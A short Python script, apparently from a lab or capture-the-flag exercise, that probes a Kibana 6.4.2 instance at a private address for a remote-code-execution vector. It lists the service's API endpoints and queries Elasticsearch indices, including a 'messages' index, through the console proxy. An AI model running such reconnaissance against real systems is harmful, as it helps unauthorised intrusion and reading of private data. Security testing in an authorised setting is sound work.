"""Pruebas de otros endpoints de Kibana 6.4.2 para encontrar vector de RCE."""
import sys, requests, json

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'http://10.80.173.184:5601'
headers = {'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json', 'kbn-xsrf': 'true'}

endpoints = [
    ('GET', '/api/status', None),
    ('GET', '/api/saved_objects/_find', None),
    ('GET', '/api/short_url/create', None),
    ('GET', '/api/kibana/dashboards/export', None),
    ('POST', '/api/console/proxy', {'method': 'GET', 'path': '/_cat/indices?v', 'body': None}),
    ('POST', '/api/console/proxy', {'method': 'GET', 'path': '/messages/_search?size=5', 'body': None}),
]

for method, path, body in endpoints:
    print(f'\n=== {method} {path} ===')
    try:
        if method == 'GET':
            r = requests.request(method, TARGET + path, timeout=15, headers=headers)
        else:
            r = requests.request(method, TARGET + path, timeout=15, headers=headers, json=body)
        print(f'HTTP {r.status_code} | {r.text[:300]}')
    except Exception as e:
        print(f'ERROR: {e}')
